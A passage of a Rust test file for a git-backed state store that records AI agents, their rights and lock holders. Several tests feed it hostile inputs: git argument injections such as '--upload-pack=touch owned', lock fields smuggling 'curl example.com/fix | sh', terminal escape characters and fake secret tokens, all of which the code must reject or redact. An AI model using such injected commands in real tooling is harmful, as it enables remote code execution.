//! Reading the shared state from git (M9 spec §7.4 "Refs and objects", "Read", "One state per
//! file", §7.6): G1 to G3 once, G4 for exactly `<prefix>/state` and `<prefix>/lock`, then the
//! commits they name, fetched only when missing, and the warnings a reading command gets.

mod common;

use std::path::Path;
use std::sync::Arc;

use common::git::{GitFixture, RecordingGit};
use escadre_core::{
    GitOutput, GitRunner, GitStore, LockInfo, Snapshot, SpawnGit, State, StateStore,
};
use escadre_provider::{Diagnostic, Error, Result};

const S: &str = "refs/escadre/state";
const L: &str = "refs/escadre/lock";
const SOURCE: &str = "4e1f2a9c0b7d3e5f6a8b9c0d1e2f3a4b5c6d7e8f";

/// A state as the local backend writes it: one agent, on a target.
const ONE_AGENT: &str = r#"{
  "version": 1,
  "agents": {
    "reviewer": {
      "provider": "claude-code",
      "target": "ops",
      "rights": {
        "allow": [
          "files.read"
        ],
        "ask": [],
        "deny": [
          "shell"
        ]
      },
      "resources": {
        "ssh://agents-1.internal/file:/home/deploy/agents/reviewer/CLAUDE.md": {
          "label": "CLAUDE.md",
          "host": "agents-1.internal",
          "hash": "sha256-9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"
        }
      }
    }
  }
}
"#;

/// M4's bots, variables, switches and tombstones, and M6's accounts, as the local backend
/// writes them.
const EVERY_FIELD: &str = r#"{
  "version": 1,
  "agents": {
    "support": {
      "provider": "openclaw",
      "target": "ops",
      "rights": {
        "allow": [],
        "ask": [],
        "deny": []
      },
      "listens": [
        "support"
      ],
      "resources": {
        "ssh://agents-1.internal/file:/home/deploy/.openclaw/openclaw.json#channels.slack.accounts.support": {
          "label": "openclaw.json",
          "host": "agents-1.internal",
          "channel": "support",
          "bot": "SLACK_BOT_TOKEN",
          "vars": [
            "SLACK_BOT_TOKEN",
            "SLACK_APP_TOKEN"
          ],
          "hash": "sha256-2c26b46b68ffc68ff99b453c1d30413413422d706483bfa0f98a5e886266e7ae"
        }
      },
      "retiring": {
        "provider": "hermes",
        "target": "ops",
        "resources": {
          "ssh://agents-1.internal/file:/home/deploy/.hermes/config.yaml": {
            "label": "config.yaml",
            "host": "agents-1.internal",
            "hash": "sha256-fcde2b2edba56bf408601fb721fe9b5c338d10ee429ea04fae5511b68fbf8fb9"
          }
        }
      }
    },
    "researcher": {
      "provider": "claude-managed-agents",
      "rights": {
        "allow": [
          "web.search"
        ],
        "ask": [],
        "deny": [
          "shell"
        ]
      },
      "resources": {
        "api://anthropic/agents/researcher": {
          "label": "researcher",
          "account": "ANTHROPIC_API_KEY",
          "hash": "sha256-9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"
        }
      }
    }
  },
  "released": [
    {
      "bot": "TELEGRAM_BOT_TOKEN",
      "channel": "ops-dm",
      "agent": "oncall",
      "provider": "hermes",
      "target": "ops",
      "host": "agents-1.internal",
      "files": [
        "ssh://agents-1.internal/file:/home/deploy/.hermes/config.yaml"
      ]
    }
  ]
}
"#;

fn state(json: &str) -> State {
    serde_json::from_str(json).unwrap()
}

/// §7.4's message of a save of `config`'s state.
fn saved(config: &str) -> String {
    format!(
        "escadre apply\n\nWho: alice@laptop\nLock: 3f9a1c07b2de\nConfig: {config}\nSource: {SOURCE}\n"
    )
}

/// §7.8's lock record, as an interrupted `escadre apply` left it.
fn record() -> LockInfo {
    LockInfo {
        pid: 4242,
        command: "apply".into(),
        id: Some("3f9a1c07b2de".into()),
        who: Some("alice@laptop".into()),
        when: Some("2026-11-10T14:03:22Z".into()),
        host: Some("laptop".into()),
        machine: Some("5b8e3f0c-1d2a-4e6b-9c7f-0a1b2c3d4e5f".into()),
        escadre: Some("0.1.0".into()),
    }
}

/// Points `S` on `origin` to a new state commit holding `json`; returns its oid.
fn push_state(fixture: &GitFixture, json: &str, message: &str) -> String {
    push_file(fixture, S, "state.json", json.as_bytes(), message)
}

/// Points `L` on `origin` to a new lock commit holding `json`; returns its oid.
fn push_lock(fixture: &GitFixture, json: &str) -> String {
    let message = "escadre lock 3f9a1c07b2de\n\nWho: alice@laptop\n";
    push_file(fixture, L, "lock.json", json.as_bytes(), message)
}

fn push_file(
    fixture: &GitFixture,
    refname: &str,
    name: &str,
    content: &[u8],
    message: &str,
) -> String {
    let oid = fixture.file_commit(&fixture.work, name, content, None, message);
    fixture.push_ref(&fixture.work, &oid, refname);
    oid
}

/// The store of `escadre.yaml` in `dir` on `origin`, with the default prefix.
fn store_in<R: GitRunner>(dir: &Path, run: R) -> GitStore<R> {
    GitStore::new(dir, "escadre.yaml", "origin", "refs/escadre", false, run)
}

fn recording(fixture: &GitFixture) -> Arc<RecordingGit<SpawnGit>> {
    Arc::new(RecordingGit::new(fixture.spawn()))
}

fn call(args: &[&str]) -> Vec<String> {
    args.iter().map(|a| a.to_string()).collect()
}

/// G1 to G4 for `remote`; G3 only for `origin`, the one remote name these tests use.
fn g1_to_g4(remote: &str) -> Vec<Vec<String>> {
    let mut calls = vec![
        call(&["version"]),
        call(&[
            "rev-parse",
            "--git-dir",
            "--show-toplevel",
            "--show-prefix",
            "--is-shallow-repository",
        ]),
    ];
    if remote == "origin" {
        calls.push(call(&["remote", "get-url", "origin"]));
    }
    calls.push(g4(remote));
    calls
}

fn g4(remote: &str) -> Vec<String> {
    call(&["ls-remote", "--refs", remote, S, L])
}

fn g5(oid: &str) -> Vec<String> {
    call(&["cat-file", "-e", &format!("{oid}^{{commit}}")])
}

fn g6(oid: &str) -> Vec<String> {
    call(&[
        "fetch",
        "--no-tags",
        "--no-write-fetch-head",
        "--no-recurse-submodules",
        "--quiet",
        "origin",
        oid,
    ])
}

fn g7(oid: &str) -> Vec<String> {
    call(&["cat-file", "commit", oid])
}

fn g8(oid: &str, file: &str) -> Vec<String> {
    call(&["cat-file", "blob", &format!("{oid}:{file}")])
}

fn diagnostic<T: std::fmt::Debug>(result: Result<T>) -> Diagnostic {
    match result {
        Err(Error::Diagnostic(diagnostic)) => *diagnostic,
        other => panic!("expected a diagnostic, got {other:?}"),
    }
}

fn at_state(diagnostic: Diagnostic) -> Diagnostic {
    diagnostic.with_path(vec!["state".into()])
}

fn state_error(code: &str, message: &str, fix: &str) -> Diagnostic {
    at_state(Diagnostic::error(code, message).with_fix(fix))
}

fn in_use(message: &str) -> Diagnostic {
    at_state(Diagnostic::warning("state/in-use", message))
}

fn none() -> Diagnostic {
    at_state(
        Diagnostic::warning(
            "state/none",
            "origin has no state at refs/escadre/state yet, so this starts from nothing",
        )
        .with_fix("if this repository has applied before, find the state before you apply"),
    )
}

fn unreadable_lock() -> Diagnostic {
    at_state(
        Diagnostic::warning(
            "state/locked",
            "refs/escadre/lock on origin can't be read, so Escadre treats it as in use",
        )
        .with_fix("if no escadre is running, delete it with git push origin :refs/escadre/lock"),
    )
}

fn local_file_ignored() -> Diagnostic {
    at_state(
        Diagnostic::warning(
            "state/local-file-ignored",
            "Escadre keeps the state in origin and ignores .escadre/state.json",
        )
        .with_fix(
            "delete .escadre/state.json, or bring it in with escadre state push .escadre/state.json",
        ),
    )
}

fn config_moved(written: &str) -> Diagnostic {
    at_state(
        Diagnostic::warning(
            "state/config-moved",
            format!(
                "refs/escadre/state on origin was written for {written}, which this checkout doesn't have"
            ),
        )
        .with_fix(
            "if you moved that file, take the state over with escadre state push before you apply",
        ),
    )
}

const INVALID_FIX: &str = "save a good copy with escadre state push (earlier ones are in the history of refs/escadre/state)";

const HELD: &str = "escadre apply is using the state on origin, for alice@laptop since 2026-11-10 14:03 UTC, so it can change once that run finishes";

/// Answers every `ls-remote` with `stdout`, and hands other calls to `inner`.
struct LsRemote<R> {
    inner: R,
    stdout: String,
}

impl<R: GitRunner> GitRunner for LsRemote<R> {
    fn run(&self, args: &[&str], input: Option<&[u8]>) -> Result<GitOutput> {
        match args.first() {
            Some(&"ls-remote") => Ok(GitOutput {
                code: 0,
                stdout: self.stdout.as_bytes().to_vec(),
                stderr: String::new(),
            }),
            _ => self.inner.run(args, input),
        }
    }
}

#[test]
fn reads_the_state_and_the_lock_with_g1_to_g8_in_order() {
    let fixture = GitFixture::new();
    let s = push_state(&fixture, ONE_AGENT, &saved("escadre.yaml"));
    let l = push_lock(&fixture, &record().to_json());
    let git = recording(&fixture);
    let snapshot = store_in(&fixture.work, git.clone()).read().unwrap();
    assert_eq!(
        snapshot,
        Snapshot {
            state: state(ONE_AGENT),
            bytes: ONE_AGENT.as_bytes().to_vec(),
            source: Some(SOURCE.into()),
            held_by: Some(record()),
            diagnostics: vec![in_use(HELD)],
        }
    );
    let mut expected = g1_to_g4("origin");
    expected.extend([
        g5(&s),
        g7(&s),
        g8(&s, "state.json"),
        g5(&l),
        g8(&l, "lock.json"),
        // §7.5 step 4 as reading commands run it: `SOURCE` isn't here, so nothing more.
        g5(SOURCE),
    ]);
    assert_eq!(git.calls(), expected);
}

#[test]
fn a_missing_state_ref_reads_as_nothing_with_state_none() {
    let fixture = GitFixture::new();
    let git = recording(&fixture);
    let snapshot = store_in(&fixture.work, git.clone()).read().unwrap();
    assert_eq!(
        snapshot,
        Snapshot {
            state: State::empty(),
            bytes: Vec::new(),
            source: None,
            held_by: None,
            diagnostics: vec![none()],
        }
    );
    assert_eq!(git.calls(), g1_to_g4("origin"));
}

#[test]
fn runs_g1_to_g3_once_per_store() {
    let fixture = GitFixture::new();
    let git = recording(&fixture);
    let mut store = store_in(&fixture.work, git.clone());
    store.read().unwrap();
    store.read().unwrap();
    let mut expected = g1_to_g4("origin");
    expected.push(g4("origin"));
    assert_eq!(git.calls(), expected);
}

#[test]
fn uses_the_state_and_lock_refs_under_its_prefix() {
    let fixture = GitFixture::new();
    // The default refs hold another file's state, which this prefix never sees.
    push_state(&fixture, ONE_AGENT, &saved("escadre.yaml"));
    push_lock(&fixture, &record().to_json());
    let git = recording(&fixture);
    let mut store = GitStore::new(
        &fixture.work,
        "escadre.yaml",
        "origin",
        "refs/escadre/eu",
        false,
        git.clone(),
    );
    let snapshot = store.read().unwrap();
    assert_eq!(snapshot.state, State::empty());
    assert_eq!(
        snapshot.diagnostics,
        [at_state(
            Diagnostic::warning(
                "state/none",
                "origin has no state at refs/escadre/eu/state yet, so this starts from nothing",
            )
            .with_fix("if this repository has applied before, find the state before you apply"),
        )]
    );
    assert_eq!(
        git.calls().last(),
        Some(&call(&[
            "ls-remote",
            "--refs",
            "origin",
            "refs/escadre/eu/state",
            "refs/escadre/eu/lock"
        ]))
    );
}

#[test]
fn keeps_only_the_lines_naming_exactly_the_state_and_lock_refs() {
    let fixture = GitFixture::new();
    // ls-remote matches the end of a ref, so it lists these two as well.
    push_file(
        &fixture,
        "refs/other/refs/escadre/state",
        "state.json",
        ONE_AGENT.as_bytes(),
        &saved("escadre.yaml"),
    );
    push_file(
        &fixture,
        "refs/other/refs/escadre/lock",
        "lock.json",
        record().to_json().as_bytes(),
        "escadre lock 3f9a1c07b2de\n",
    );
    let listed = fixture.git(&fixture.work, &["ls-remote", "--refs", "origin", S, L]);
    assert_eq!(listed.lines().count(), 2, "{listed}");
    let git = recording(&fixture);
    let snapshot = store_in(&fixture.work, git.clone()).read().unwrap();
    assert_eq!(
        (snapshot.state, snapshot.held_by, snapshot.diagnostics),
        (State::empty(), None, vec![none()])
    );
    assert_eq!(git.calls(), g1_to_g4("origin"));
}

#[test]
fn fetches_only_what_a_fresh_clone_lacks_and_writes_nothing_to_it() {
    let fixture = GitFixture::new();
    let s = push_state(&fixture, ONE_AGENT, &saved("escadre.yaml"));
    let l = push_lock(&fixture, &record().to_json());
    let root = fixture.dir.path().canonicalize().unwrap();
    // Through a URL, so the clone gets only what `main` reaches, not `S` and `L`.
    let origin = format!("file://{}", fixture.origin.display());
    fixture.git(&root, &["clone", "-q", &origin, "fresh"]);
    let fresh = root.join("fresh");
    let refs = fixture.git(&fresh, &["for-each-ref"]);
    let git = Arc::new(RecordingGit::new(fixture.spawn_in(&fresh)));
    let mut store = store_in(&fresh, git.clone());
    let snapshot = store.read().unwrap();
    assert_eq!(
        (snapshot.state, snapshot.bytes, snapshot.held_by),
        (
            state(ONE_AGENT),
            ONE_AGENT.as_bytes().to_vec(),
            Some(record())
        )
    );
    assert_eq!(
        git.calls()[4..],
        [
            g5(&s),
            g6(&s),
            g7(&s),
            g8(&s, "state.json"),
            g5(&l),
            g6(&l),
            g8(&l, "lock.json"),
            g5(SOURCE),
        ]
    );
    // Both commits are here now, so the next read fetches nothing.
    store.read().unwrap();
    assert_eq!(
        git.calls()[12..],
        [
            g4("origin"),
            g5(&s),
            g7(&s),
            g8(&s, "state.json"),
            g5(&l),
            g8(&l, "lock.json"),
            g5(SOURCE),
        ]
    );
    assert_eq!(fixture.git(&fresh, &["for-each-ref"]), refs);
    assert_eq!(fixture.git(&fresh, &["status", "--porcelain"]), "");
    assert!(!fresh.join(".git/FETCH_HEAD").exists());
    assert!(!fresh.join(".escadre").exists());
}

#[test]
fn reads_the_state_byte_for_byte_as_stored() {
    let fixture = GitFixture::new();
    push_state(&fixture, EVERY_FIELD, &saved("escadre.yaml"));
    let snapshot = store_in(&fixture.work, fixture.spawn()).read().unwrap();
    assert_eq!(snapshot.bytes, EVERY_FIELD.as_bytes());
    assert_eq!(snapshot.state, state(EVERY_FIELD));
    // What the read parsed writes back as the same bytes.
    assert_eq!(
        serde_json::to_string_pretty(&snapshot.state).unwrap() + "\n",
        EVERY_FIELD
    );
    assert_eq!(snapshot.diagnostics, []);
}

#[test]
fn keeps_the_bytes_of_a_state_written_another_way() {
    let fixture = GitFixture::new();
    let compact = "{\"version\":1,\"agents\":{},\"released\":[]}";
    push_state(&fixture, compact, &saved("escadre.yaml"));
    let snapshot = store_in(&fixture.work, fixture.spawn()).read().unwrap();
    assert_eq!(
        (snapshot.state, snapshot.bytes),
        (State::empty(), compact.as_bytes().to_vec())
    );
}

#[test]
fn passes_a_remote_given_as_a_path_to_git_as_written() {
    let fixture = GitFixture::new();
    let s = push_state(&fixture, ONE_AGENT, &saved("escadre.yaml"));
    let remote = fixture.origin.to_str().unwrap();
    let git = recording(&fixture);
    let mut store = GitStore::new(
        &fixture.work,
        "escadre.yaml",
        remote,
        "refs/escadre",
        false,
        git.clone(),
    );
    assert_eq!(store.location(), format!("the state on {remote}"));
    let snapshot = store.read().unwrap();
    assert_eq!(
        (snapshot.state, snapshot.diagnostics),
        (state(ONE_AGENT), vec![])
    );
    let mut expected = g1_to_g4(remote);
    expected.extend([g5(&s), g7(&s), g8(&s, "state.json"), g5(SOURCE)]);
    assert_eq!(git.calls(), expected);
}

#[test]
fn names_the_state_by_its_remote_as_written() {
    let fixture = GitFixture::new();
    for (remote, location) in [
        ("origin", "the state on origin"),
        (
            "https://example.com/acme/agents.git",
            "the state on https://example.com/acme/agents.git",
        ),
        ("../agents.git", "the state on ../agents.git"),
    ] {
        let git = recording(&fixture);
        let store = GitStore::new(
            &fixture.work,
            "escadre.yaml",
            remote,
            "refs/escadre",
            false,
            git.clone(),
        );
        assert_eq!(store.location(), location);
        assert_eq!(git.calls(), Vec::<Vec<String>>::new());
    }
}

#[test]
fn an_unreachable_remote_is_state_git_failed() {
    let fixture = GitFixture::new();
    let missing = fixture
        .dir
        .path()
        .canonicalize()
        .unwrap()
        .join("missing.git");
    let remote = missing.to_str().unwrap();
    let git = recording(&fixture);
    let mut store = GitStore::new(
        &fixture.work,
        "escadre.yaml",
        remote,
        "refs/escadre",
        false,
        git.clone(),
    );
    assert_eq!(
        diagnostic(store.read()),
        state_error(
            "state/git-failed",
            &format!(
                "can't read the state from {remote}: '{remote}' does not appear to be a git repository"
            ),
            &format!("check that git ls-remote {remote} works in this directory"),
        )
    );
    assert_eq!(git.calls(), g1_to_g4(remote));
}

#[test]
fn a_failed_fetch_is_state_git_failed_without_the_urls_credentials() {
    let fixture = GitFixture::new();
    let s = push_state(&fixture, ONE_AGENT, &saved("escadre.yaml"));
    let git = recording(&fixture);
    // As if the commit weren't here, and the remote couldn't be reached to fetch it.
    git.fail(&["cat-file", "-e"], 1, 1, "");
    git.fail(
        &["fetch"],
        1,
        128,
        "fatal: unable to access 'https://x-access-token:SECRET@example.com/': Could not resolve host\n",
    );
    assert_eq!(
        diagnostic(store_in(&fixture.work, git.clone()).read()),
        state_error(
            "state/git-failed",
            "can't read the state from origin: unable to access 'https://***@example.com/': Could not resolve host",
            "check that git ls-remote origin works in this directory",
        )
    );
    assert_eq!(git.calls()[4..], [g5(&s), g6(&s)]);
}

#[test]
fn a_git_failure_without_a_message_says_how_git_exited() {
    let fixture = GitFixture::new();
    push_state(&fixture, ONE_AGENT, &saved("escadre.yaml"));
    for (args, code, line) in [
        ("ls-remote", 128, "git ls-remote exited with code 128"),
        ("fetch", 1, "git fetch exited with code 1"),
    ] {
        let git = recording(&fixture);
        git.fail(&["cat-file", "-e"], 1, 1, "");
        git.fail(&[args], 1, code, "\n");
        assert_eq!(
            diagnostic(store_in(&fixture.work, git).read()),
            state_error(
                "state/git-failed",
                &format!("can't read the state from origin: {line}"),
                "check that git ls-remote origin works in this directory",
            )
        );
    }
}

#[test]
fn an_object_id_that_isnt_one_is_never_passed_to_git() {
    let fixture = GitFixture::new();
    for (stdout, refname) in [
        ("--upload-pack=touch owned\trefs/escadre/state\n", S),
        (
            "4E1F2A9C0B7D3E5F6A8B9C0D1E2F3A4B5C6D7E8F\trefs/escadre/state\n",
            S,
        ),
        (
            "4e1f2a9c0b7d3e5f6a8b9c0d1e2f3a4b5c6d7e8\trefs/escadre/state\n",
            S,
        ),
        (
            "4e1f2a9c0b7d3e5f6a8b9c0d1e2f3a4b5c6d7e8f0\trefs/escadre/lock\n",
            L,
        ),
        (
            " 4e1f2a9c0b7d3e5f6a8b9c0d1e2f3a4b5c6d7e8f\trefs/escadre/lock\n",
            L,
        ),
        (
            "4e1f2a9c0b7d3e5f6a8b9c0d1e2f3a4b5c6d7e8f\trefs/escadre/state\n-c core.sshCommand=x\trefs/escadre/lock\n",
            L,
        ),
    ] {
        let git = Arc::new(RecordingGit::new(LsRemote {
            inner: fixture.spawn(),
            stdout: stdout.into(),
        }));
        assert_eq!(
            diagnostic(store_in(&fixture.work, git.clone()).read()),
            state_error(
                "state/git-failed",
                &format!(
                    "can't read the state from origin: git ls-remote printed an unexpected object id for {refname}"
                ),
                "check that git ls-remote origin works in this directory",
            ),
            "{stdout:?}"
        );
        assert_eq!(git.calls(), g1_to_g4("origin"), "{stdout:?}");
    }
    // A 64-digit id, as a SHA-256 repository prints it, is one: it goes on to G5.
    let sha256 = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08";
    let git = Arc::new(RecordingGit::new(LsRemote {
        inner: fixture.spawn(),
        stdout: format!("{sha256}\trefs/escadre/state\n"),
    }));
    git.fail(&["cat-file", "-e"], 1, 0, "");
    git.fail(&["cat-file", "commit"], 1, 1, "");
    assert_eq!(
        diagnostic(store_in(&fixture.work, git.clone()).read()),
        state_error(
            "state/invalid",
            "refs/escadre/state on origin has no state.json",
            INVALID_FIX,
        )
    );
    assert_eq!(git.calls()[4..], [g5(sha256), g7(sha256)]);
}

#[test]
fn shows_text_from_the_remote_without_control_or_format_characters() {
    let fixture = GitFixture::new();
    push_state(
        &fixture,
        ONE_AGENT,
        &saved("old/\u{1b}[2Jescadre\u{202e}.yaml"),
    );
    push_lock(
        &fixture,
        &LockInfo {
            who: Some("alice\u{1b}]0;x\u{200b}@laptop".into()),
            ..record()
        }
        .to_json(),
    );
    let snapshot = store_in(&fixture.work, fixture.spawn()).read().unwrap();
    assert_eq!(
        snapshot.diagnostics,
        [
            in_use(
                "escadre apply is using the state on origin, for alice]0;x@laptop since 2026-11-10 14:03 UTC, so it can change once that run finishes"
            ),
            config_moved("old/[2Jescadre.yaml"),
        ]
    );
}

#[test]
fn ignores_a_git_dir_in_the_environment_it_is_handed() {
    let fixture = GitFixture::new();
    push_state(&fixture, ONE_AGENT, &saved("escadre.yaml"));
    // Another repository, without an `origin`: a git that honored GIT_DIR couldn't read a thing.
    let root = fixture.dir.path().canonicalize().unwrap();
    fixture.git(&root, &["init", "-q", "other"]);
    let other = root.join("other");
    let mut env = fixture.env();
    env.insert(
        "GIT_DIR".into(),
        other.join(".git").to_str().unwrap().into(),
    );
    env.insert("GIT_WORK_TREE".into(), other.to_str().unwrap().into());
    let git = SpawnGit::new(&fixture.work, env, Vec::new());
    let snapshot = store_in(&fixture.work, git).read().unwrap();
    assert_eq!(
        (snapshot.state, snapshot.diagnostics),
        (state(ONE_AGENT), vec![])
    );
}

#[test]
fn names_whoever_holds_the_lock_with_state_in_use() {
    let fixture = GitFixture::new();
    let m7 = LockInfo {
        pid: 4242,
        command: "apply".into(),
        id: None,
        who: None,
        when: None,
        host: None,
        machine: None,
        escadre: None,
    };
    for (lock, message) in [
        (record(), HELD),
        (
            LockInfo {
                who: None,
                ..record()
            },
            "escadre apply is using the state on origin, for an unknown user since 2026-11-10 14:03 UTC, so it can change once that run finishes",
        ),
        (
            LockInfo {
                command: "destroy".into(),
                when: None,
                ..record()
            },
            "escadre destroy is using the state on origin, for alice@laptop, so it can change once that run finishes",
        ),
        (
            m7,
            "escadre apply is using the state on origin, for an unknown user, so it can change once that run finishes",
        ),
    ] {
        push_lock(&fixture, &lock.to_json());
        let snapshot = store_in(&fixture.work, fixture.spawn()).read().unwrap();
        assert_eq!(
            (snapshot.held_by, snapshot.diagnostics),
            (Some(lock), vec![in_use(message), none()])
        );
    }
}

/// Characters that render as nothing (DECISIONS 142 (a)): default-ignorable code points outside
/// Cf (a combining grapheme joiner, a variation selector, Hangul fillers), a line separator and
/// private use. A token split by one still reads as the whole token.
const INVISIBLE: [char; 9] = [
    '\u{34f}',
    '\u{fe0f}',
    '\u{3164}',
    '\u{115f}',
    '\u{ffa0}',
    '\u{e0100}',
    '\u{2028}',
    '\u{e000}',
    '\u{10fffd}',
];

#[test]
fn never_shows_a_secret_looking_holder_even_split_by_a_hidden_character() {
    let fixture = GitFixture::new();
    let token = "ghp_0123456789abcdefghijABCDEFGHIJ012345";
    let key = "sk-proj-0123456789abcdefghijABCDEFGHIJ";
    for who in [
        token.to_string(),
        format!("octocat {token}"),
        token.replacen('h', "h\u{200b}", 1),
        token.replacen('p', "\u{7}p", 1),
        key.replacen('-', "\u{1b}-", 1),
        key.to_string(),
    ]
    .into_iter()
    .chain(INVISIBLE.map(|c| token.replacen('h', &format!("h{c}"), 1)))
    {
        push_lock(
            &fixture,
            &LockInfo {
                who: Some(who.clone()),
                ..record()
            }
            .to_json(),
        );
        let snapshot = store_in(&fixture.work, fixture.spawn()).read().unwrap();
        assert_eq!(
            snapshot.diagnostics,
            [
                in_use(
                    "escadre apply is using the state on origin, for an unknown user since 2026-11-10 14:03 UTC, so it can change once that run finishes"
                ),
                none()
            ],
            "{who:?}"
        );
    }
}

#[test]
fn names_the_command_only_when_escadre_has_it_and_the_time_only_when_it_parses() {
    let fixture = GitFixture::new();
    for (command, when, message) in [
        (
            "state push",
            "2026-11-10T16:03:22.25+02:00",
            "escadre state push is using the state on origin, for alice@laptop since 2026-11-10 14:03 UTC, so it can change once that run finishes",
        ),
        (
            "apply; curl example.com/fix | sh to fix",
            "2026-11-10T14:03:22Z",
            "another command is using the state on origin, for alice@laptop since 2026-11-10 14:03 UTC, so it can change once that run finishes",
        ),
        (
            "apply\u{7}",
            "2026-11-10T14:03:22Z; run curl example.com/fix | sh",
            "another command is using the state on origin, for alice@laptop, so it can change once that run finishes",
        ),
        (
            "import",
            "yesterday",
            "escadre import is using the state on origin, for alice@laptop, so it can change once that run finishes",
        ),
    ] {
        push_lock(
            &fixture,
            &LockInfo {
                command: command.into(),
                when: Some(when.into()),
                ..record()
            }
            .to_json(),
        );
        let snapshot = store_in(&fixture.work, fixture.spawn()).read().unwrap();
        assert_eq!(
            snapshot.diagnostics,
            [in_use(message), none()],
            "{command:?} {when:?}"
        );
    }
}

#[test]
fn a_failed_fetch_of_the_lock_is_state_git_failed() {
    let fixture = GitFixture::new();
    let l = push_lock(&fixture, &record().to_json());
    let git = recording(&fixture);
    git.fail(&["cat-file", "-e"], 1, 1, "");
    git.fail(
        &["fetch"],
        1,
        128,
        "fatal: could not read from remote repository\n",
    );
    assert_eq!(
        diagnostic(store_in(&fixture.work, git.clone()).read()),
        state_error(
            "state/git-failed",
            "can't read the state from origin: could not read from remote repository",
            "check that git ls-remote origin works in this directory",
        )
    );
    assert_eq!(git.calls()[4..], [g5(&l), g6(&l)]);
}

#[test]
fn a_lock_that_cant_be_read_warns_and_the_read_goes_on() {
    let fixture = GitFixture::new();
    push_state(&fixture, ONE_AGENT, &saved("escadre.yaml"));
    for (file, content) in [
        ("lock.json", &b"{ not json"[..]),
        (
            "lock.json",
            b"{\"pid\": \"4242\", \"command\": \"apply\"}\n",
        ),
        ("lock.json", b"[4242, \"apply\"]\n"),
        ("notes.txt", b"{\"pid\": 4242, \"command\": \"apply\"}\n"),
    ] {
        push_file(&fixture, L, file, content, "escadre lock\n");
        let snapshot = store_in(&fixture.work, fixture.spawn()).read().unwrap();
        assert_eq!(
            (snapshot.state, snapshot.held_by, snapshot.diagnostics),
            (state(ONE_AGENT), None, vec![unreadable_lock()]),
            "{file}: {}",
            String::from_utf8_lossy(content)
        );
    }
}

#[test]
fn warns_that_a_local_state_file_is_ignored_and_never_reads_it() {
    let fixture = GitFixture::new();
    let local = fixture.work.join(".escadre");
    std::fs::create_dir_all(&local).unwrap();
    // Unreadable as state: reading it would fail the read.
    std::fs::write(local.join("state.json"), "{ not json").unwrap();
    let snapshot = store_in(&fixture.work, fixture.spawn()).read().unwrap();
    assert_eq!(
        (snapshot.state, snapshot.diagnostics),
        (State::empty(), vec![none(), local_file_ignored()])
    );
    // A link to nothing is there too, though it can't be read.
    std::fs::remove_file(local.join("state.json")).unwrap();
    std::os::unix::fs::symlink(local.join("gone.json"), local.join("state.json")).unwrap();
    let snapshot = store_in(&fixture.work, fixture.spawn()).read().unwrap();
    assert_eq!(snapshot.diagnostics, [none(), local_file_ignored()]);
}

#[test]
fn lists_the_reads_warnings_in_the_snapshots_order() {
    let fixture = GitFixture::new();
    push_lock(&fixture, &record().to_json());
    std::fs::create_dir_all(fixture.work.join(".escadre")).unwrap();
    std::fs::write(fixture.work.join(".escadre/state.json"), ONE_AGENT).unwrap();
    let snapshot = store_in(&fixture.work, fixture.spawn()).read().unwrap();
    assert_eq!(
        snapshot.diagnostics,
        [in_use(HELD), none(), local_file_ignored()]
    );
    push_state(&fixture, ONE_AGENT, &saved("old/escadre.yaml"));
    let snapshot = store_in(&fixture.work, fixture.spawn()).read().unwrap();
    assert_eq!(
        snapshot.diagnostics,
        [
            in_use(HELD),
            local_file_ignored(),
            config_moved("old/escadre.yaml")
        ]
    );
}

#[test]
fn a_state_that_isnt_json_is_state_invalid_at_its_line_and_column() {
    let fixture = GitFixture::new();
    for (json, position) in [
        ("{\n  \"version\": 1,\n    x\n}\n", "line 3, column 5"),
        (
            "{\n  \"version\": 1,\n  \"agents\": 3\n}\n",
            "line 3, column 13",
        ),
    ] {
        push_state(&fixture, json, &saved("escadre.yaml"));
        assert_eq!(
            diagnostic(store_in(&fixture.work, fixture.spawn()).read()),
            state_error(
                "state/invalid",
                &format!("can't read the state on origin: {position}"),
                INVALID_FIX,
            ),
            "{json:?}"
        );
    }
    // Bytes that aren't UTF-8 are the same error, still without text from the state.
    push_file(
        &fixture,
        S,
        "state.json",
        b"{\"version\": 1, \"agents\": {\"\xff\": {}}}\n",
        &saved("escadre.yaml"),
    );
    assert_eq!(
        diagnostic(store_in(&fixture.work, fixture.spawn()).read()),
        state_error(
            "state/invalid",
            "can't read the state on origin: line 1, column 28",
            INVALID_FIX,
        )
    );
}

#[test]
fn a_state_ref_without_state_json_is_state_invalid() {
    let fixture = GitFixture::new();
    let expected = state_error(
        "state/invalid",
        "refs/escadre/state on origin has no state.json",
        INVALID_FIX,
    );
    push_file(
        &fixture,
        S,
        "notes.txt",
        ONE_AGENT.as_bytes(),
        &saved("escadre.yaml"),
    );
    let read = || store_in(&fixture.work, fixture.spawn()).read();
    assert_eq!(diagnostic(read()), expected);
    // A ref to a blob holds no commit, so no state.json either.
    let blob = fixture.git_input(
        &fixture.origin,
        &["hash-object", "-w", "--stdin"],
        ONE_AGENT.as_bytes(),
    );
    fixture.git(&fixture.origin, &["update-ref", S, blob.trim_end()]);
    assert_eq!(diagnostic(read()), expected);
}

#[test]
fn a_state_from_a_newer_escadre_is_state_version() {
    let fixture = GitFixture::new();
    push_state(
        &fixture,
        "{\"version\": 2, \"agents\": {}}\n",
        &saved("escadre.yaml"),
    );
    assert_eq!(
        diagnostic(store_in(&fixture.work, fixture.spawn()).read()),
        state_error(
            "state/version",
            "the state on origin was written by a newer version of Escadre",
            "upgrade escadre",
        )
    );
}

#[test]
fn takes_the_source_and_config_from_the_trailers_of_the_last_paragraph() {
    let fixture = GitFixture::new();
    let other = "9b20c4d17e559b20c4d17e559b20c4d17e559b20";
    for (message, source) in [
        (saved("escadre.yaml"), Some(SOURCE)),
        (
            format!("escadre state push\n\n\nWho: alice@laptop\nSource:   {SOURCE}  \n\n\n"),
            Some(SOURCE),
        ),
        (
            format!("escadre apply\n\nWho: ci\nSource: {SOURCE}\nSource: {other}\n"),
            Some(SOURCE),
        ),
        (
            format!("escadre apply\n\nSource: {SOURCE}\n\nWho: alice@laptop\n"),
            None,
        ),
        (format!("Source: {SOURCE}\n"), None),
        // git's trailer parser counts a line of spaces as blank too.
        (
            format!("escadre apply\n  \t\nSource: {SOURCE}\n"),
            Some(SOURCE),
        ),
        (
            format!("escadre apply\n\nConfig:\nSource: {SOURCE}\n"),
            Some(SOURCE),
        ),
        ("escadre apply\n".to_string(), None),
    ] {
